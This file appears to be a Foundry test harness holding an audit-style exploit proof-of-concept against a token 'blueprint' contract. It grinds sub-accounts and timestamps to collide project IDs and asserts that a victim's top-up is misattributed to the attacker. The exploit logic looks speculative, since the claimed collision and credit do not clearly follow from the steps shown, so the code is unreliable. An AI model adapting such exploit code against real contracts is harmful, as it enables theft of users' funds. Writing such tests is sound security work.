// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L08_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_front_run", 1);

        // normal protocol setup
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        mockToken.mint(attacker, 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // victim creates a project and tops up a realistic amount
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        bytes32 vPid = blueprint.createProjectID();
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();

        uint256 victimTopUp = blueprint.userTopUpMp(victim, address(mockToken));
        assertEq(victimTopUp, 100e18, "victim top-up setup failed");

        // attacker tries to land on the same projectId by grinding
        // (timestamp, sender) pairs via createProjectID, then tops up dust
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        bytes32 aPid;
        bool collided;
        for (uint256 i = 0; i < 50; i++) {
            vm.warp(block.timestamp + 1);
            // each iteration from a fresh derived attacker sub-account
            address sub = address(uint160(uint256(keccak256(abi.encodePacked("sub", i)))));
            vm.stopPrank();
            vm.startPrank(sub);
            aPid = blueprint.createProjectID();
            if (aPid == vPid) {
                collided = true;
                break;
            }
            vm.stopPrank();
            vm.startPrank(attacker);
        }
        vm.stopPrank();

        // attacker tops up dust on (claimed) shared project
        vm.startPrank(attacker);
        blueprint.userTopUp(address(mockToken), 1);
        vm.stopPrank();

        // ASSERT harmful outcome: attacker's top-up credited with victim's
        // amount / shared latestProjectID misattribution
        assertTrue(collided, "no projectId collision found");
        assertEq(
            blueprint.userTopUpMp(attacker, address(mockToken)),
            100e18 + 1,
            "attacker top-up not misattributed from victim"
        );
        assertEq(
            blueprint.getLatestUserProjectID(attacker), vPid, "attacker latestProjectID not hijacked"
        );
    }
}
